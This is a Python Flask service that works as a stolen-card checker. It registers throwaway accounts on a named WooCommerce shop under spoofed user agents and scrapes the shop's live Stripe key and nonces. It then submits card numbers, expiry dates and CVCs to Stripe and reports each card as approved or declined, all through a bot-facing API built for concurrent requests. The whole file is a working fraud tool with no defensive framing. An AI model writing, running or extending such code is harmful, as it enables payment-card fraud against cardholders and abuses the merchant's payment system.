import os
import re
import uuid

import requests
from flask import Flask, request, jsonify, render_template_string
from user_agent import generate_user_agent

app = Flask(__name__)

LINK = "https://pkyboo.com"

DECLINE_MESSAGES = (
    'Your card was declined.',
    'Your card could not be set up for future usage.',
    'Your card number is incorrect.',
    'Your card has expired.',
    'Your CVC number is incorrect.',
)


def find(pattern, text):
    match = re.search(pattern, text)
    return match.group(1) if match else None


def Paymnt(ccx):
    parts = [part.strip() for part in ccx.strip().split('|')]
    if len(parts) != 4:
        return 'Invalid card format ⚠️'
    number, month, year, cvc = parts

    if '20' in year:
        year = year.split('20', 1)[1]

    user = generate_user_agent()
    session = requests.Session()
    session.headers['user-agent'] = user

    page = session.get(f'{LINK}/my-account/').text
    register_nonce = find(r'name="woocommerce-register-nonce" value="(.*?)"', page)
    if not register_nonce:
        return 'Page not found ⚠️'

    session.post(f'{LINK}/my-account/', data={
        'username': f'u_{uuid.uuid4().hex[:8]}',
        'email': f'u_{uuid.uuid4().hex[:8]}@gmail.com',
        'password': f'P_{uuid.uuid4().hex[:8]}!',
        'woocommerce-register-nonce': register_nonce,
        'register': 'Register',
    })

    page = session.get(f'{LINK}/my-account/add-payment-method/').text

    public_key = find(r'(pk_live_[A-Za-z0-9_-]+)', page)
    if not public_key:
        return 'Registration failed or page not found ⚠️'

    account_id = find(r'(acct_[A-Za-z0-9_-]+)', page)
    account = f'&_stripe_account={account_id}' if account_id else ''

    ajax_nonce = (
        find(r'"createAndConfirmSetupIntentNonce":"(.*?)"', page)
        or find(r'"createSetupIntentNonce":"(.*?)"', page)
    )
    if not ajax_nonce:
        return 'The add key was not found ⚠️'

    stripe_response = session.post(
        'https://api.stripe.com/v1/payment_methods',
        headers={
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'user-agent': user,
        },
        data={
            'type': 'card',
            'card[number]': number,
            'card[cvc]': cvc,
            'card[exp_year]': year,
            'card[exp_month]': month,
            'allow_redisplay': 'unspecified',
            'billing_details[address][postal_code]': '10080',
            'billing_details[address][country]': 'US',
            'payment_user_agent': 'stripe.js/6c35f76878; stripe-js-v3/6c35f76878; payment-element; deferred-intent',
            'key': f'{public_key}{account}',
        },
    ).json()

    payment_id = stripe_response.get('id')
    if not payment_id:
        return 'There is no option to add the Visa card details, or there is a problem with the website ⚠️'

    response = session.post(
        f'{LINK}/wp-admin/admin-ajax.php',
        headers={
            'content-type': 'application/x-www-form-urlencoded',
            'referer': f'{LINK}/my-account/add-payment-method/',
            'origin': LINK,
            'user-agent': user,
        },
        data={
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': ajax_nonce,
        },
    )

    try:
        payload = response.json()
    except ValueError:
        payload = {}

    if payload.get('success') is True:
        return 'Approved'

    message = ((payload.get('data') or {}).get('error') or {}).get('message')
    if message:
        return message

    body = response.text
    for text in DECLINE_MESSAGES:
        if text in body:
            return text

    return body[:200] if body else 'Empty response ⚠️'


# ==================== BOT API ====================

@app.route('/stipeauth', methods=['GET'])
def stipeauth():
    cc = request.args.get('cc', '').strip()
    if not cc:
        return jsonify(success=False, result='Missing ?cc= parameter'), 400

    result = Paymnt(cc)
    approved = result == 'Approved'

    return jsonify(success=approved, result=result), 200


@app.route('/check', methods=['POST'])
def check():
    if request.is_json:
        ccx = request.get_json().get('ccx', '')
    else:
        ccx = request.form.get('ccx', '')

    if not ccx:
        return jsonify(success=False, error='Missing card data'), 400

    result = Paymnt(ccx)
    return jsonify(success=(result == 'Approved'), result=result)


# ==================== MAIN ====================

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    # threaded=True is important for concurrent bot requests
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)